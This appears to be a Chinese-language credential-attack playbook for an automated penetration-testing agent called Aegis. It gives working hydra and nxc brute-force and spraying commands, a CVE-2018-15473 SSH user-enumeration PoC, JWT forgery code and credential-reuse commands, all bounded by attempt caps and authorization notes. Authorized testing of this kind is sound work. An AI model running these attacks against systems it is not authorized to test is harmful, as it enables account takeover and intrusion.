# 认证与口令攻击 — 实战手册 (credential-attack)
> 维护说明：本手册为 Aegis 通用战术参考，命令以本机 Kali 工具链实测为准；修改请同步 SKILL.md 索引与 docs/designs/60-常规渗透测试技能缺漏审计与参考库补全方案.md。

> 所有命令中的 `<HOST>` `<PORT>` `<USER>` `<PASS>` 均为占位符；执行前必须确认目标在授权范围内，并遵守任务指引给出的尝试上限。

## 锁定策略与限流探测 (Lockout & Rate Probe) <a id="lockout-probe"></a>

### 1. 适用场景
- 已确认存在口令认证入口（Web 登录 / Basic / SSH / FTP / SMB / 数据库），但不确定是否存在锁定、验证码、速率限制。

### 2. 标准排查作业流 (SOP)

```bash
# HTTP 表单：连续 6~10 次固定错误口令，记录 状态码 / 响应长度 / 耗时 / 提示文案
for i in $(seq 1 8); do
  curl -s -o /tmp/lock_$i.html -w "try=$i code=%{http_code} size=%{size_download} time=%{time_total}\n" \
    -m 8 -X POST "http://<HOST>:<PORT>/login" \
    -d "username=<USER>&password=wrong-probe-$i"
done
grep -Ei "lock|locked|too many|captcha|retry|blocked|invalid|incorrect" /tmp/lock_*.html | head -20
```

判据：
- 出现 `429`、`Retry-After`、验证码、明确的「账号已锁定」→ **存在限流/锁定**；
- 状态码与响应长度逐次不变、无延时增长 → 大概率无限流（仍须按硬上限执行）；
- 响应时延随次数线性增长 → 可能存在软限速，降低并发。

```bash
# SMB：读取域/本地口令策略（需要任意可用账号；null/guest 亦可尝试）
nxc smb <HOST> -u '<USER>' -p '<PASS>' --pass-pol
# 输出重点：Lockout Threshold / Observation Window / Lockout Duration / Min Password Length
```

SSH 报错语义必须分清（**误判会导致错误结项**）：

| 回显 | 含义 | 处置 |
| :--- | :--- | :--- |
| `Permission denied (publickey,password)` | 口令错误或用户不存在 | 无法区分存在性，需先枚举 |
| `Too many authentication failures` | **客户端**一次连接内提供的密钥过多（`MaxAuthTries`），不是账号锁定 | 加 `-o PubkeyAuthentication=no -o PreferredAuthentications=password` 重试 |
| `Connection closed by remote host` | 可能触发防护/`fail2ban`，或服务端异常 | 停止加压，降频并核对服务是否仍存活 |
| `Account locked due to N failed logins` | 真实锁定 | 立即停止该账号，改用其他账号或等待窗口 |

### 3. 注意事项与限制
- 禁止用同一账号把错误次数刷到锁定阈值以上「验证锁定是否存在」；
- 探测本身也是攻击流量，必须计入任务硬上限并在 summary 中报数。

---

## 有界爆破与口令喷洒 (Bounded Brute Force & Spraying) <a id="bounded-bruteforce"></a>

### 1. 适用场景
- 无锁定或锁定阈值已知；已获得用户清单；任务明确给出尝试上限。

### 2. 字典裁剪（禁止无界）

```bash
# 主题词变体（按线索保留原大小写/年份/符号）
printf '%s\n' '<PASS>' '<PASS>1' '<PASS>!' '<PASS>2024' '<PASS>123' | sort -u > /tmp/pw_theme.txt

# 默认/常见口令（按需取前 N 行）
head -n 200 /usr/share/seclists/Passwords/Common-Credentials/2023-200_most_used_passwords.txt > /tmp/pw_top.txt
head -n 300 /usr/share/wordlists/rockyou.txt >> /tmp/pw_top.txt
sort -u /tmp/pw_top.txt -o /tmp/pw_top.txt && wc -l /tmp/pw_top.txt

# 用户名清单
head -n 50 /usr/share/seclists/Usernames/top-usernames-shortlist.txt > /tmp/users.txt
```

### 3. 各协议最小命令（全部带并发与超时约束）

```bash
# SSH（-t 2 并发、-f 命中即停、-o 落盘、-s 非标端口）
hydra -l '<USER>' -P /tmp/pw_top.txt -t 2 -f -o /tmp/hydra_ssh.txt \
      -s <PORT> ssh://<HOST>

# FTP / MySQL / PostgreSQL / RDP / SMB
hydra -l '<USER>' -P /tmp/pw_top.txt -t 2 -f -s <PORT> ftp://<HOST>
hydra -l root      -P /tmp/pw_top.txt -t 2 -f -s <PORT> mysql://<HOST>
hydra -l postgres  -P /tmp/pw_top.txt -t 2 -f -s <PORT> postgres://<HOST>
hydra -l Administrator -P /tmp/pw_top.txt -t 2 -f -s <PORT> rdp://<HOST>
hydra -l '<USER>' -P /tmp/pw_top.txt -t 2 -f -s <PORT> smb://<HOST>
```

HTTP 登录表单（`F=` 失败特征必须取自基线回显，不能用猜的）：

```bash
# 先取一次失败基线，确认失败文案/跳转
curl -s -i -m 8 -X POST "http://<HOST>:<PORT>/login" -d 'username=<USER>&password=bad' | head -20

# 再交给 hydra；F= 后为失败特征（也可用 S= 成功特征）
hydra -l '<USER>' -P /tmp/pw_top.txt -t 2 -f -s <PORT> <HOST> \
  http-post-form "/login:username=^USER^&password=^PASS^:F=Invalid credentials"
```

### 4. 口令喷洒（有锁定策略时）

```bash
# 单口令 × 多用户，每账号仅 1 次；--continue-on-success 保留所有命中
nxc smb <HOST> -u /tmp/users.txt -p 'Summer2024!' --continue-on-success
# 命中后立即用凭据池登记，并对同一批用户换第二个候选口令前先等待观察窗
```

### 5. 自写有界验证骨架（需要熔断/复杂协议时）

```python
# 关键约束：CAP 总次数、CONC 并发、DELAY 间隔、连续异常熔断，全部硬编码
CAP, CONC, DELAY, BREAK_AFTER = 300, 2, 0.5, 3
```

- 每轮只允许一个字典文件、一个用户集合；
- 结束输出：`attempts=实际次数, elapsed=秒, locked=是否触发限流, hit=命中凭据`。

### 6. 验证判据 (Oracle)
- 命中：出现会话 Cookie / 跳转面板 / `id`/`whoami` 回显 / SSH 建立会话；
- 未命中：达到硬上限且无上述回显，**必须报「未命中 + 实际次数」**，不得写「口令不可破」的绝对结论。

### 7. 注意事项与限制
- 现代 WAF 会按 `User-Agent`/TLS 指纹识别 `hydra`；被拦时先降频，不要换更大字典；
- 高价值账号（admin/root）优先用主题词小字典，避免触发锁定；
- 同一目标禁止并行多套爆破脚本（互相叠加会瞬间打满锁定阈值）。

---

## SSH 用户名枚举 (SSH User Enumeration) <a id="ssh-user-enum"></a>

### 1. 适用场景
- 目标为 `OpenSSH < 7.7`（CVE-2018-15473）；需要在不触发口令失败的前提下确认账号存在性。

### 2. 标准排查作业流 (SOP)

```bash
# 离线确认版本适用性，并镜像 PoC
searchsploit --json openssh <VERSION> | jq '.RESULTS_EXPLOIT[] | {Title, "EDB-ID", Codes}'
searchsploit -m 45210        # 镜像到当前目录
python2 45210.py <HOST> --port <PORT> <USER>
# 输出语义：[+] Valid username  → 账号存在
#           [*] Invalid username → 账号不存在
```

若环境无 `python2`，用 paramiko 复刻「省略 sig_attached 的畸形 publickey 请求」，判别依据以 PoC 源码为准：

```python
import paramiko, socket, sys
host, port, user = sys.argv[1], int(sys.argv[2]), sys.argv[3]
s = socket.socket(); s.settimeout(6); s.connect((host, port))
t = paramiko.Transport(s); t.start_client(timeout=6)
try:
    t.auth_publickey(user, paramiko.RSAKey.generate(2048))
    print("CONNECTED(unexpected)", user)
except paramiko.ssh_exception.AuthenticationException:
    print("EXISTS_OR_REJECTED", user)
except Exception as e:
    print("DIFF", user, type(e).__name__)
```

必须先用「肯定不存在的随机用户名」与「已知存在的用户名」各测一次做对照，只有两类回显稳定可分时才可批量枚举。

### 3. 验证判据 (Oracle)
- 存在/不存在两类回显在 3 次重复中稳定区分；
- 枚举出的账号能在后续口令阶段正常产生 `Permission denied`（而不是 `invalid user`）。

### 4. 注意事项与限制
- 单次枚举不宜超过 ~50 个用户名，间隔 ≥0.3s；
- 版本 ≥7.7（已修复）时本手法无效，直接转常规用户名清单+口令验证。

---

## HTTP Basic 与表单认证 (HTTP Basic & Form) <a id="http-basic-and-form"></a>

### 1. 适用场景
- `401` + `WWW-Authenticate: Basic realm="..."`；或存在 HTML 登录表单。

### 2. 标准排查作业流 (SOP)

```bash
# Basic：先确认基线（无凭据 401、realm 原文）
curl -sI -m 8 "http://<HOST>:<PORT>/" | grep -Ei "^HTTP|www-authenticate"

# 有界网格（用户 × 少量口令），只读判定 200/302
for u in <USER>; do for p in '<PASS>' '<PASS>1' '<PASS>!'; do
  code=$(curl -s -o /dev/null -w '%{http_code}' -m 6 -u "$u:$p" "http://<HOST>:<PORT>/")
  echo "$u:$p -> $code"
done; done
```

**认证覆盖不对称检查（高频真实缺陷）**：
- `401` 只出现在某个路径/方法/端口时，逐一对比：同路径不同方法（`GET` vs `POST`）、同内容不同端口、静态文件直链、目录索引页；
- 常见缺陷：Basic 只保护 `GET /`，而源目录/静态文件/备份文件在另一端口或另一路径完全可读。

```bash
# 表单：先取失败基线，再用 hydra 的有界模式
curl -s -i -m 8 -X POST "http://<HOST>:<PORT>/login" -d 'user=<USER>&pass=bad' | head -30
hydra -l '<USER>' -P /tmp/pw_top.txt -t 2 -f -s <PORT> <HOST> \
  http-post-form "/login:user=^USER^&pass=^PASS^:F=Invalid"
```

### 3. 验证判据 (Oracle)
- Basic：带凭据返回 `200` 且响应体与匿名 `401` 明显不同；
- 表单：返回会话 Cookie 或跳转到登录后页面（`Location` 不再是登录页）。

### 4. 注意事项与限制
- 不要用 `-L` 让 curl 自动跟随到登录页后误判 200；
- 表单可能有 CSRF token/一次性 nonce，此时需先 GET 取 token 再 POST，不能直接上 hydra。

---

## JWT 解码与伪造 (JWT Attack) <a id="jwt-attack"></a>

### 1. 适用场景
- Cookie / `Authorization: Bearer` 中出现三段式 `xxx.yyy.zzz`；payload 含 `role`/`uid`/`tenant` 等字段。

### 2. 标准排查作业流 (SOP)

```bash
# 取 token（示例：从响应头/ Cookie 提取）
TOKEN='<JWT>'
python3 - "$TOKEN" <<'PY'
import base64, json, sys
def d(s): return base64.urlsafe_b64decode(s + '=' * (-len(s) % 4))
h, p, sig = sys.argv[1].split('.')
print("header :", json.loads(d(h)))
print("payload:", json.loads(d(p)))
print("sig_len:", len(d(sig)))
PY
```

按成本从低到高验证：

1. **`alg=none`**：把 header 改为 `{"alg":"none","typ":"JWT"}`，签名段留空，重放受保护接口；
2. **HS256 弱密钥**：用常见密钥字典复算签名（`secret`/`password`/应用名/线索词）；
3. **RS256→HS256**：若能取得公钥（`/.well-known/jwks.json`、证书、源码），用公钥 PEM 作为 HMAC 密钥复算；
4. **claim 篡改**：仅在能复算签名时改 `role`/`uid`；不能复算就只做只读越权验证，不伪造；
5. **`kid`/`jku` 注入**：仅在服务端确实会按 `kid` 取文件/按 `jku` 拉取时才尝试，禁止盲打。

```python
import base64, hmac, hashlib, json
def e(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()
def d(s): return base64.urlsafe_b64decode(s + '=' * (-len(s) % 4))
tok = open('/tmp/jwt.txt').read().strip()
h, p, _ = tok.split('.')
# 复用原 header/payload，仅重算签名（HS256 + 已知密钥）
sig = e(hmac.new(b'<SECRET>', f'{h}.{p}'.encode(), hashlib.sha256).digest())
print(f'{h}.{p}.{sig}')
```

### 3. 验证判据 (Oracle)
- 受保护接口从 `401/403` 变为 `200`，且返回的**对象/字段与原身份不同**（证明服务端采信了伪造声明）；
- 仅「响应长度变化」不算，必须有业务字段或状态码的确定性差异。

### 4. 注意事项与限制
- 只改 payload 不重算签名 = 必然失败，不要浪费轮次；
- `alg=none` 若被拒，立即停手转弱密钥/公钥复用，不要尝试全量密钥爆破。

---

## 凭据复用与多端口复验 (Credential Reuse) <a id="credential-reuse"></a>

### 1. 适用场景
- 已获得任意账号口令/私钥/Token；需要确认其横向价值。

### 2. 标准排查作业流 (SOP)

```bash
# 1) 同一主机所有已开放认证端口复验（示例：SSH 非交互）
sshpass -p '<PASS>' ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  -o PreferredAuthentications=password -o PubkeyAuthentication=no \
  -p <PORT> '<USER>'@<HOST> 'id; hostname; sudo -l -n 2>/dev/null | head'

# 2) 回环/内网监听服务（需已有 Shell 或隧道）：改连 127.0.0.1 的 SSH/DB/管理面板
# 3) SMB/FTP/DB 同口令复验
nxc smb <HOST> -u '<USER>' -p '<PASS>'
curl -s -m 8 -u '<USER>:<PASS>' "http://<HOST>:<PORT>/" -o /dev/null -w '%{http_code}\n'
```

```bash
# 4) 私钥复用的正确姿势：显式指定算法协商（旧服务常见 ssh-rsa 被新客户端拒绝）
ssh -i <KEY> -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    -o HostKeyAlgorithms=+ssh-rsa -o PubkeyAcceptedAlgorithms=+ssh-rsa \
    -p <PORT> '<USER>'@<HOST> 'id'
```

### 3. 验证判据 (Oracle)
- 复验返回 `uid=<N>` / 数据库 `SELECT 1` / 面板登录后页面；
- 同一口令在 ≥2 个服务生效时，按「高价值服务优先」登记并在 summary 中单列。

### 4. 注意事项与限制
- 复验不是爆破：每个服务最多 1~2 次，失败即记录「该服务不通用」；
- 离线哈希（MD5/SHA1/SHA256/NTLM）破解流程见 `forensics-stego#hash-cracking`；
- 命中后立即 `aegis_record_credential`；私钥需登记指纹（`ssh-keygen -lf`）而不是整段贴入 summary；
- 严禁把凭据写入任何会被提交的文件（`work/` 临时文件用完即删）。
